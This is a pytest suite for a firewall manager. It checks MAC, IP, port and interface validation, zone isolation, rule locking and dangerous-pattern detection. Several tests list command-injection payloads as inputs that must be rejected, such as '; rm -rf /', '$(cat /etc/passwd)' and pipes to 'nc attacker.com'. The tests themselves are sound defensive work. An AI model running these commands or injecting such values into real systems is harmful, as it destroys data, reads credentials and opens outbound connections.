#!/usr/bin/env python3

import asyncio
import re
from datetime import UTC, datetime
from types import SimpleNamespace
from unittest.mock import AsyncMock, patch

import pytest
import pytest_asyncio

from api.network.firewall import (
    FirewallAction,
    FirewallChain,
    FirewallManager,
    FirewallRule,
)
from api.network.netfilter import nft

DEFAULT_ZONE_NAMES = frozenset({"admin", "trusted", "guest", "iot", "isolation"})


@pytest.fixture(autouse=True)
def bootstrap_firewall_state(monkeypatch):
    from api.network.zones.manager import zone_manager

    monkeypatch.setattr(zone_manager, "zones", {})

    monkeypatch.setattr(FirewallManager, "_is_flat_mode", lambda self: False)


def _is_error_result(result: object) -> bool:
    rule_result_ok = getattr(FirewallManager, "rule_result_ok", None)
    if callable(rule_result_ok):
        return not rule_result_ok(result)
    return isinstance(result, str) and result.startswith("error:")


def _fake_db() -> SimpleNamespace:
    return SimpleNamespace(
        set=AsyncMock(return_value=True),
        get=AsyncMock(return_value=None),
        delete=AsyncMock(return_value=True),
        keys=AsyncMock(return_value=[]),
    )


@pytest.mark.asyncio
class TestFirewallSecurity:

    @pytest_asyncio.fixture
    async def firewall_manager(self):
        mock_config = type(
            "C",
            (),
            {
                "network": type(
                    "N",
                    (),
                    {
                        "ENABLE_DYNAMIC_FIREWALL": True,
                        "TRUSTED_VLAN": 10,
                        "GUEST_VLAN": 20,
                        "IOT_VLAN": 30,
                        "ISOLATED_VLAN": 99,
                        "ADMIN_VLAN": 5,
                    },
                )()
            },
        )()
        with patch("api.network.firewall.get_config", return_value=mock_config):
            manager = FirewallManager()
            yield manager

    async def test_command_injection_blocked_in_mac_address(self, firewall_manager):
        malicious_macs = [
            "00:11:22:33:44:55; rm -rf /",
            "00:11:22:33:44:55 && echo pwned",
            "00:11:22:33:44:55`whoami`",
            "00:11:22:33:44:55$(whoami)",
            "00:11:22:33:44:55|nc attacker.com 1337",
        ]

        for malicious_mac in malicious_macs:
            with patch.object(
                firewall_manager, "_apply_rule", new_callable=AsyncMock
            ) as mock_apply:
                fake_db = _fake_db()
                with patch("api.network.firewall.db", fake_db):
                    result = await firewall_manager.add_device_rule(
                        mac_address=malicious_mac,
                        zone="trusted",
                        created_by="attacker",
                    )

                assert _is_error_result(
                    result
                ), f"Malicious MAC {malicious_mac!r} was accepted: {result!r}"
                mock_apply.assert_not_called()
                fake_db.set.assert_not_called()

    async def test_command_injection_blocked_in_ip_address(self, firewall_manager):
        malicious_ips = [
            "192.168.1.1; rm -rf /",
            "192.168.1.1 && curl attacker.com",
            "192.168.1.1`whoami`",
            "192.168.1.1$(cat /etc/passwd)",
        ]

        for malicious_ip in malicious_ips:
            rule = FirewallRule(
                rule_id="test_rule",
                chain=FirewallChain.INPUT,
                action=FirewallAction.DROP,
                source_ip=malicious_ip,
                created_at=datetime.now(UTC),
                created_by="test",
            )

            result = firewall_manager._validate_rule_inputs(rule)
            assert result is False, f"Malicious IP {malicious_ip} passed validation!"

    async def test_zone_isolation_enforced(self, firewall_manager):
        assert "iot" in firewall_manager.zones
        assert "trusted" in firewall_manager.zones

        iot_zone = firewall_manager.zones["iot"]

        assert iot_zone.inter_zone_access.get("trusted") is False
        assert iot_zone.inter_zone_access.get("guest") is False
        assert iot_zone.inter_zone_access.get("admin") is False
        assert iot_zone.inter_zone_access.get("isolation") is False

        isolation_zone = firewall_manager.zones["isolation"]
        assert isolation_zone.inter_zone_access.get("admin") is False
        assert isolation_zone.inter_zone_access.get("trusted") is False
        assert isolation_zone.inter_zone_access.get("guest") is False
        assert isolation_zone.inter_zone_access.get("iot") is False
        assert isolation_zone.default_action == FirewallAction.DROP

    async def test_default_zones_pass_inter_zone_symmetry(self, firewall_manager):
        firewall_manager.assert_inter_zone_symmetry()

        zones = firewall_manager.zones
        zone_names = set(zones.keys())
        for zone_name, zone_cfg in zones.items():
            other_names = zone_names - {zone_name}
            missing = other_names - set(zone_cfg.inter_zone_access.keys())
            assert not missing, (
                f"Zone {zone_name!r} missing inter_zone_access entries for "
                f"{sorted(missing)} — every zone must declare a True/False "
                "decision for every other zone."
            )

    async def test_mac_address_validation(self, firewall_manager):
        invalid_macs = [
            "invalid-mac",
            "00:11:22:33:44",
            "00:11:22:33:44:55:66",
            "ZZ:ZZ:ZZ:ZZ:ZZ:ZZ",
            "00-11-22-33-44-55-extra",
            "",
            "00:11:22:33:44:55\n00:11:22:33:44:66",
        ]

        for invalid_mac in invalid_macs:
            with patch.object(
                firewall_manager, "_apply_rule", new_callable=AsyncMock
            ) as mock_apply:
                fake_db = _fake_db()
                with patch("api.network.firewall.db", fake_db):
                    result = await firewall_manager.add_device_rule(
                        mac_address=invalid_mac, zone="trusted", created_by="test"
                    )

                assert _is_error_result(
                    result
                ), f"Invalid MAC {invalid_mac!r} was accepted: {result!r}"
                assert "MAC address" in result, result
                mock_apply.assert_not_called()
                fake_db.set.assert_not_called()

    async def test_ip_address_validation(self, firewall_manager):
        invalid_ips = [
            "999.999.999.999",
            "192.168.1",
            "192.168.1.1.1",
            "abc.def.ghi.jkl",
            "192.168.1.1/",
            "192.168.1.1/33",
        ]

        for invalid_ip in invalid_ips:
            rule = FirewallRule(
                rule_id="test_rule",
                chain=FirewallChain.INPUT,
                action=FirewallAction.DROP,
                source_ip=invalid_ip,
                source_mac="00:11:22:33:44:55",
                created_at=datetime.now(UTC),
                created_by="test",
            )

            result = firewall_manager._validate_rule_inputs(rule)
            assert result is False, f"Invalid IP {invalid_ip} passed validation!"

    async def test_port_validation(self, firewall_manager):
        invalid_ports = [
            "99999",
            "-1",
            "abc",
            "80;rm -rf /",
            "80 && curl attacker.com",
        ]

        for invalid_port in invalid_ports:
            rule = FirewallRule(
                rule_id="test_rule",
                chain=FirewallChain.INPUT,
                action=FirewallAction.ACCEPT,
                dest_port=invalid_port,
                created_at=datetime.now(UTC),
                created_by="test",
            )

            result = firewall_manager._validate_rule_inputs(rule)
            assert result is False


@pytest.mark.asyncio
class TestFirewallRaceConditions:

    @pytest_asyncio.fixture
    async def firewall_manager(self):
        with patch("api.network.firewall.get_config") as _get_config:
            mock_config = _get_config.return_value
            mock_config.network.ENABLE_DYNAMIC_FIREWALL = True
            mock_config.network.TRUSTED_VLAN = 10
            mock_config.network.GUEST_VLAN = 20
            mock_config.network.IOT_VLAN = 30
            mock_config.network.ISOLATED_VLAN = 99

            manager = FirewallManager()
            yield manager

    async def test_concurrent_rule_addition_uses_locking(self, firewall_manager):
        mac_address = "00:11:22:33:44:55"
        n_calls = 10

        class _TrackingLock(asyncio.Lock):
            acquisitions = 0
            active = 0
            max_active = 0

            async def __aenter__(self):
                await self.acquire()
                self.acquisitions += 1
                self.active += 1
                self.max_active = max(self.max_active, self.active)
                await asyncio.sleep(0)

            async def __aexit__(self, exc_type, exc, tb):
                self.active -= 1
                self.release()

        tracking_lock = _TrackingLock()
        firewall_manager._operation_lock = tracking_lock

        exec_state = {"active": 0, "max_active": 0, "calls": 0}

        async def fake_nft(op, args, stdin):
            if op != "nft_apply":
                return b'{"nftables": []}'
            exec_state["calls"] += 1
            exec_state["active"] += 1
            exec_state["max_active"] = max(
                exec_state["max_active"], exec_state["active"]
            )
            await asyncio.sleep(0)
            exec_state["active"] -= 1
            return b'{"nftables": []}'

        fake_db = _fake_db()
        nft.set_runner(fake_nft)
        with patch("api.network.firewall.db", fake_db):
            tasks = [
                firewall_manager.add_device_rule(
                    mac_address=mac_address, zone="trusted", created_by=f"user_{i}"
                )
                for i in range(n_calls)
            ]
            try:
                results = await asyncio.gather(*tasks, return_exceptions=True)
            finally:
                nft.set_runner(None)

        assert not any(isinstance(r, BaseException) for r in results), results
        assert all(
            isinstance(r, str) and r.startswith("device_") for r in results
        ), results
        assert fake_db.set.await_count == n_calls

        assert tracking_lock.acquisitions == n_calls
        assert tracking_lock.max_active == 1, "operation lock allowed overlap"
        assert tracking_lock.active == 0, "operation lock leaked"

        assert exec_state["calls"] >= n_calls
        assert exec_state["max_active"] == 1, "nft writes overlapped"

    async def test_rule_removal_with_locking(self, firewall_manager):
        rule_id = "test_rule_123"

        lock1 = await firewall_manager._get_rule_lock(rule_id)
        lock2 = await firewall_manager._get_rule_lock(rule_id)

        assert lock1 is lock2
        assert isinstance(lock1, asyncio.Lock)


@pytest.mark.asyncio
class TestFirewallFunctionality:

    @pytest_asyncio.fixture
    async def firewall_manager(self):
        with patch("api.network.firewall.get_config") as _get_config:
            mock_config = _get_config.return_value
            mock_config.network.ENABLE_DYNAMIC_FIREWALL = True
            mock_config.network.TRUSTED_VLAN = 10
            mock_config.network.GUEST_VLAN = 20
            mock_config.network.IOT_VLAN = 30
            mock_config.network.ISOLATED_VLAN = 99

            manager = FirewallManager()
            yield manager

    async def test_firewall_initialization(self, firewall_manager):
        assert firewall_manager.enabled is True
        assert set(firewall_manager.zones) == DEFAULT_ZONE_NAMES
        assert firewall_manager.zones["isolation"].default_action == (
            FirewallAction.DROP
        )

    async def test_add_device_rule_valid_mac(self, firewall_manager):
        valid_mac = "00:11:22:33:44:55"

        fake_db = _fake_db()
        with patch.object(
            firewall_manager, "_apply_rule", new_callable=AsyncMock
        ) as mock_apply:
            with patch("api.network.firewall.db", fake_db):
                mock_apply.return_value = True

                rule_id = await firewall_manager.add_device_rule(
                    mac_address=valid_mac, zone="trusted", created_by="admin"
                )

        assert not _is_error_result(rule_id), rule_id
        assert rule_id.startswith("device_")
        assert valid_mac.replace(":", "") in rule_id
        mock_apply.assert_called_once()
        fake_db.set.assert_awaited_once()
        stored_key, stored_rule = fake_db.set.await_args.args
        assert stored_key == f"firewall_rule:{rule_id}"
        assert stored_rule["source_mac"] == valid_mac

    async def test_add_device_rule_invalid_zone(self, firewall_manager):
        with patch.object(
            firewall_manager, "_apply_rule", new_callable=AsyncMock
        ) as mock_apply:
            result = await firewall_manager.add_device_rule(
                mac_address="00:11:22:33:44:55",
                zone="nonexistent_zone",
                created_by="test",
            )

        assert _is_error_result(result), result
        assert "Invalid zone" in result, result
        mock_apply.assert_not_called()

    async def test_temporary_rule_has_expiration(self, firewall_manager):
        with patch.object(
            firewall_manager, "_apply_rule", new_callable=AsyncMock
        ) as mock_apply:
            with patch("api.network.firewall.db", _fake_db()):
                mock_apply.return_value = True

                result = await firewall_manager.add_device_rule(
                    mac_address="00:11:22:33:44:55",
                    zone="trusted",
                    duration_hours=24,
                    created_by="admin",
                )

        assert not _is_error_result(result), result
        applied_rule = mock_apply.call_args[0][0]
        assert applied_rule.temporary is True
        assert applied_rule.expires_at is not None
        assert applied_rule.expires_at > applied_rule.created_at

    async def test_firewall_disabled_returns_early(self):
        with patch("api.network.firewall.get_config") as _get_config:
            mock_config = _get_config.return_value
            mock_config.network.ENABLE_DYNAMIC_FIREWALL = False
            mock_config.network.TRUSTED_VLAN = 10
            mock_config.network.GUEST_VLAN = 20
            mock_config.network.IOT_VLAN = 30
            mock_config.network.ISOLATED_VLAN = 99

            manager = FirewallManager()

            with patch.object(
                manager, "_apply_rule", new_callable=AsyncMock
            ) as mock_apply:
                result = await manager.add_device_rule(
                    mac_address="00:11:22:33:44:55", zone="trusted", created_by="test"
                )

                assert result == "disabled"
                mock_apply.assert_not_called()

    async def test_dangerous_pattern_detection(self, firewall_manager):
        assert (
            len(firewall_manager.dangerous_patterns) >= 10
        ), "Should have at least 10 dangerous patterns"

        expected_patterns = [
            r";\s*rm\s",
            r";\s*dd\s",
            r"`[^`]*`",
            r"\$\([^)]*\)",
        ]
        configured = {p.pattern for p in firewall_manager.dangerous_patterns}
        for expected in expected_patterns:
            assert expected in configured, f"Missing pattern: {expected}"

        for pattern in firewall_manager.dangerous_patterns:
            assert isinstance(pattern, re.Pattern)
            assert len(pattern.pattern) > 0

        for payload in [
            "00:11:22:33:44:55; rm -rf /",
            "x; dd if=/dev/zero",
            "00:11:22:33:44:55`whoami`",
            "00:11:22:33:44:55$(whoami)",
            "x | nc attacker.com 1337",
        ]:
            assert firewall_manager._contains_dangerous_patterns(
                payload
            ), f"Payload not flagged: {payload!r}"
        assert not firewall_manager._contains_dangerous_patterns("00:11:22:33:44:55")
        assert not firewall_manager._contains_dangerous_patterns("192.168.1.0/24")


@pytest.mark.asyncio
class TestFirewallValidation:

    @pytest_asyncio.fixture
    async def firewall_manager(self):
        with patch("api.network.firewall.get_config") as _get_config:
            mock_config = _get_config.return_value
            mock_config.network.ENABLE_DYNAMIC_FIREWALL = True
            mock_config.network.TRUSTED_VLAN = 10
            mock_config.network.GUEST_VLAN = 20
            mock_config.network.IOT_VLAN = 30
            mock_config.network.ISOLATED_VLAN = 99

            manager = FirewallManager()
            yield manager

    async def test_valid_mac_addresses_accepted(self, firewall_manager):
        valid_macs = [
            "00:11:22:33:44:55",
            "AA:BB:CC:DD:EE:FF",
            "00-11-22-33-44-55",
            "aa:bb:cc:dd:ee:ff",
        ]

        for mac in valid_macs:
            assert (
                firewall_manager.valid_mac_pattern.match(mac.replace("-", ":"))
                is not None
            )

    async def test_valid_ip_addresses_accepted(self, firewall_manager):
        valid_ips = [
            "192.168.1.1",
            "10.0.0.1",
            "172.16.0.1",
            "1.1.1.1",
            "255.255.255.255",
        ]

        for ip in valid_ips:
            assert firewall_manager.valid_ip_pattern.match(ip) is not None

    async def test_valid_cidr_addresses_accepted(self, firewall_manager):
        valid_cidrs = [
            "192.168.1.0/24",
            "10.0.0.0/8",
            "172.16.0.0/16",
            "192.168.1.1/32",
        ]

        for cidr in valid_cidrs:
            assert firewall_manager.valid_cidr_pattern.match(cidr) is not None

    async def test_protocol_validation(self, firewall_manager):
        valid_protocols = ["tcp", "udp", "icmp", "esp", "ah"]
        invalid_protocols = ["http", "ftp", "ssh", "invalid"]

        for proto in valid_protocols:
            assert firewall_manager.valid_protocol_pattern.match(proto) is not None

        for proto in invalid_protocols:
            assert firewall_manager.valid_protocol_pattern.match(proto) is None

    async def test_interface_name_validation(self, firewall_manager):
        valid_interfaces = ["eth0", "wlan0", "br-trusted", "vlan10"]
        invalid_interfaces = [
            "eth0; rm -rf /",
            "a" * 20,
            "eth0 && echo pwned",
        ]

        for interface in valid_interfaces:
            assert firewall_manager.valid_interface_pattern.match(interface) is not None

        for interface in invalid_interfaces:
            assert firewall_manager.valid_interface_pattern.match(interface) is None


if __name__ == "__main__":
    pytest.main([__file__, "-v"])
